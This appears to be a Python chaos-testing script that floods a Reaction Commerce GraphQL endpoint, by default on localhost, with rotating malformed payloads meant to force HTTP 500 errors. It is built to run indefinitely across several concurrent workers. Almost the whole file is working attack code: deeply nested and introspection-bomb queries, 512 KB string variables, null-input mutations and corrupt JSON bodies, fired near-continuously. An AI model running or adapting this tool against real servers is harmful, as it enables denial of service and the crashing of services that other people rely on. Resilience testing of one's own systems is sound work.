#!/usr/bin/env python3
"""
Persistent HTTP-500 trigger for the Reaction Commerce GraphQL endpoint.

This script runs INDEFINITELY — it never stops on its own.
Kill it (Ctrl-C / SIGTERM) only when the dev team has fixed the underlying issue.

Goal: continuously send requests that CAUSE the server to return HTTP 500.

Attack vectors used (rotated randomly across workers):
  1. deep_nest     — recursively nested GraphQL query that overflows resolver depth
  2. bad_variables — structurally valid query but variables with wrong types/missing fields
  3. invalid_op    — unknown operation type that bypasses 400 and hits the middleware crash path
  4. huge_string   — absurdly large string variable that blows up serialisation
  5. null_bomb     — null values in every required position
  6. malformed_json— raw truncated/corrupt JSON body (not valid at all)
  7. introspection_bomb — deeply nested introspection fragment that exhausts the resolver

Each worker fires as fast as possible (with a tiny sleep to avoid local port exhaustion).
Every response is appended as JSONL to output/500_trigger/<run_id>/requests.jsonl.
A live console summary is printed every --report-every seconds.
"""

from __future__ import annotations

import argparse
import json
import random
import signal
import sys
import threading
import time
import uuid
from collections import Counter
from datetime import datetime, timezone
from pathlib import Path
from typing import Any
from urllib.error import HTTPError, URLError
from urllib.request import Request, urlopen


# ---------------------------------------------------------------------------
# Attack-vector payloads
# ---------------------------------------------------------------------------

def _deep_nest(depth: int = 12) -> bytes:
    """Recursively nested CatalogItems query — hits GraphQL depth limiter or resolver crash."""
    shop_id = "000000000000000000000001"
    inner = f'catalogItems(shopIds: ["{shop_id}"], first: 1) {{ nodes {{ __typename'
    for _ in range(depth):
        inner += " ... on CatalogItemProduct { product { title pricing { displayPrice"
    inner += " }" * (depth * 2 + 3)
    query = f"query DeepNest {{ {inner} }}"
    return json.dumps({"query": query}).encode()


def _bad_variables() -> bytes:
    """Valid query shape but variables are all wrong types."""
    query = """
    query CatalogItems($shopIds: [ID]!, $first: ConnectionLimitInt) {
      catalogItems(shopIds: $shopIds, first: $first) {
        nodes { __typename }
      }
    }
    """
    variables = {
        "shopIds": {"nested": "object_not_an_array"},
        "first": "NaN",
    }
    return json.dumps({"query": query, "variables": variables}).encode()


def _invalid_op() -> bytes:
    """Completely unknown top-level operation to exercise unhandled middleware."""
    return json.dumps({"query": "mutation BreakIt { __NONEXISTENT_MUTATION_crash_server(x: null) }"}).encode()


def _huge_string(size_kb: int = 512) -> bytes:
    """Absurdly large string variable that exceeds typical body-parse limits."""
    big = "A" * (size_kb * 1024)
    query = "query HugeVar($x: String) { ping }"
    return json.dumps({"query": query, "variables": {"x": big}}).encode()


def _null_bomb() -> bytes:
    """All nulls in a mutation that expects concrete values — can bypass schema validation."""
    query = """
    mutation NullBomb {
      createAccount(input: null)
      updateAccount(input: null)
      addAccountEmailRecord(input: null)
    }
    """
    return json.dumps({"query": query}).encode()


def _malformed_json() -> bytes:
    """Not valid JSON — corrupted mid-stream to crash the body parser."""
    return b'{"query": "query Ping { ping }"' + b", CORRUPTED!!!"


def _introspection_bomb(depth: int = 8) -> bytes:
    """
    Deeply nested __schema introspection with circular fragment references.
    Can cause O(N^2) resolver work or stack overflow in some servers.
    """
    fragment = "fragment FieldsF on __Field { name type { name kind ofType { name kind"
    fragment += " ofType { name kind" * depth
    fragment += " } }" * depth + " } }"
    query = f"query IB {{ __schema {{ types {{ ...FieldsF }} }} }}\n{fragment}"
    return json.dumps({"query": query}).encode()


# Map name -> callable (no args) -> bytes
ATTACK_VECTORS: dict[str, Any] = {
    "deep_nest": _deep_nest,
    "bad_variables": _bad_variables,
    "invalid_op": _invalid_op,
    "huge_string": _huge_string,
    "null_bomb": _null_bomb,
    "malformed_json": _malformed_json,
    "introspection_bomb": _introspection_bomb,
}


# ---------------------------------------------------------------------------
# HTTP helper — raw bytes variant (no assumptions about valid JSON body)
# ---------------------------------------------------------------------------

def fire(url: str, body: bytes, timeout: float) -> tuple[int, str | None]:
    """
    Send a raw POST to url with body.
    Returns (http_status, optional_error_snippet).
    Status 0 means a transport error (connection refused, timeout, etc.)
    """
    req = Request(url=url, data=body, method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("Accept", "application/json")

    try:
        with urlopen(req, timeout=timeout) as resp:
            resp.read()  # drain body
            return int(resp.status), None
    except HTTPError as exc:
        snippet = exc.read(200).decode("utf-8", errors="replace")
        return int(exc.code), snippet
    except URLError as exc:
        return 0, f"URLError: {exc.reason}"
    except Exception as exc:  # noqa: BLE001
        return 0, f"{type(exc).__name__}: {exc}"


# ---------------------------------------------------------------------------
# Shared state
# ---------------------------------------------------------------------------

class State:
    def __init__(self) -> None:
        self.lock = threading.Lock()
        self.stop = False
        self.totals: Counter[int] = Counter()
        self.by_vector: Counter[str] = Counter()   # vector -> 500 count
        self.total_requests = 0
        self.first_500_at: str | None = None
        self.last_500_at: str | None = None


# ---------------------------------------------------------------------------
# Worker
# ---------------------------------------------------------------------------

def worker(wid: int, args: argparse.Namespace, state: State, log_file: Path) -> None:
    rng = random.Random(args.seed + wid * 0xDEAD)
    url = args.graphql_url
    vectors = list(ATTACK_VECTORS.keys())

    while True:
        with state.lock:
            if state.stop:
                return

        vector_name = rng.choice(vectors)
        body = ATTACK_VECTORS[vector_name]()

        t0 = time.monotonic()
        status, err = fire(url, body, timeout=args.timeout)
        latency_ms = round((time.monotonic() - t0) * 1000, 2)

        ts = datetime.now(timezone.utc).isoformat()

        with state.lock:
            state.totals[status] += 1
            state.total_requests += 1
            if status == 500:
                state.by_vector[vector_name] += 1
                state.last_500_at = ts
                if state.first_500_at is None:
                    state.first_500_at = ts

        entry = {
            "ts": ts,
            "worker": wid,
            "vector": vector_name,
            "status": status,
            "latency_ms": latency_ms,
            "error": err,
        }

        with log_file.open("a", encoding="utf-8") as fh:
            fh.write(json.dumps(entry, ensure_ascii=True) + "\n")

        time.sleep(rng.uniform(args.sleep_min, args.sleep_max))


# ---------------------------------------------------------------------------
# Reporter
# ---------------------------------------------------------------------------

def report_loop(
    args: argparse.Namespace,
    state: State,
    out_dir: Path,
    run_id: str,
    started: float,
) -> None:
    red    = "\033[91m"
    green  = "\033[92m"
    yellow = "\033[93m"
    bold   = "\033[1m"
    reset  = "\033[0m"

    while True:
        with state.lock:
            if state.stop:
                break

        time.sleep(args.report_every)

        elapsed = round(time.monotonic() - started)

        with state.lock:
            totals      = dict(state.totals)
            by_vector   = dict(state.by_vector)
            total       = state.total_requests
            first_500   = state.first_500_at
            last_500    = state.last_500_at

        err500     = totals.get(500, 0)
        ok200      = totals.get(200, 0)
        bad400     = totals.get(400, 0)
        transport  = totals.get(0, 0)

        rate = (err500 / total * 100) if total else 0.0
        colour = red if err500 > 0 else yellow

        # Sort vectors by 500 count descending
        vec_summary = "  ".join(
            f"{k}={v}" for k, v in sorted(by_vector.items(), key=lambda x: -x[1])
        ) or "none yet"

        print(
            f"\n{'─' * 64}\n"
            f"  {bold}run_id{reset}  : {run_id}\n"
            f"  elapsed : {elapsed}s   total_fired: {total}\n"
            f"  {green}200 OK{reset}  : {ok200}   "
            f"{yellow}400{reset}: {bad400}   "
            f"{red}500{reset}: {colour}{bold}{err500}{reset}   "
            f"transport_err: {transport}\n"
            f"  {bold}500 rate{reset}: {colour}{rate:.1f}%{reset}\n"
            f"  first 500 : {first_500 or 'none yet'}\n"
            f"  last  500 : {last_500 or 'none yet'}\n"
            f"  {bold}500s by vector{reset}: {vec_summary}\n"
            f"  log : {out_dir / 'requests.jsonl'}\n"
            f"{'─' * 64}",
            flush=True,
        )


# ---------------------------------------------------------------------------
# Argument parsing
# ---------------------------------------------------------------------------

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description=(
            "Permanently trigger HTTP 500 responses from the Reaction Commerce GraphQL endpoint. "
            "Runs forever until Ctrl-C. Kill only when the dev team has fixed the issue."
        )
    )
    p.add_argument("--graphql-url", default="http://localhost:4000/graphql",
                   help="Target GraphQL URL.")
    p.add_argument("--workers", type=int, default=4,
                   help="Number of concurrent attack workers.")
    p.add_argument("--timeout", type=float, default=6.0,
                   help="Per-request HTTP timeout (s).")
    p.add_argument("--sleep-min", type=float, default=0.05,
                   help="Min pause between worker requests (s).")
    p.add_argument("--sleep-max", type=float, default=0.2,
                   help="Max pause between worker requests (s).")
    p.add_argument("--report-every", type=float, default=10.0,
                   help="Console summary interval (s).")
    p.add_argument("--output-dir", default="chaos_scripting/output/500_trigger",
                   help="Directory for JSONL log files.")
    p.add_argument("--seed", type=int, default=666)
    return p.parse_args()


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

def main() -> int:
    args = parse_args()

    run_id  = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ") + "-" + uuid.uuid4().hex[:6]
    out_dir = Path(args.output_dir) / run_id
    out_dir.mkdir(parents=True, exist_ok=True)
    log_file = out_dir / "requests.jsonl"

    state = State()

    def _shutdown(sig: int, _frame: Any) -> None:  # noqa: ANN001
        print(f"\nSignal {sig} — stopping workers…", flush=True)
        with state.lock:
            state.stop = True

    signal.signal(signal.SIGINT, _shutdown)
    signal.signal(signal.SIGTERM, _shutdown)

    print(f"\033[1;91m=== PERSISTENT 500 TRIGGER ===\033[0m  run_id={run_id}", flush=True)
    print(f"  target  : {args.graphql_url}", flush=True)
    print(f"  workers : {args.workers}", flush=True)
    print(f"  vectors : {', '.join(ATTACK_VECTORS)}", flush=True)
    print(f"  output  : {out_dir}", flush=True)
    print("  Runs forever — press Ctrl-C ONLY after the dev team deploys a fix.\n", flush=True)

    threads: list[threading.Thread] = []
    started = time.monotonic()

    for i in range(args.workers):
        t = threading.Thread(target=worker, args=(i + 1, args, state, log_file), daemon=True)
        t.start()
        threads.append(t)

    report_loop(args, state, out_dir, run_id, started)

    for t in threads:
        t.join(timeout=5)

    with state.lock:
        err500 = state.totals.get(500, 0)
        total  = state.total_requests

    print(f"\nDone. total_fired={total}  total_500={err500}", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
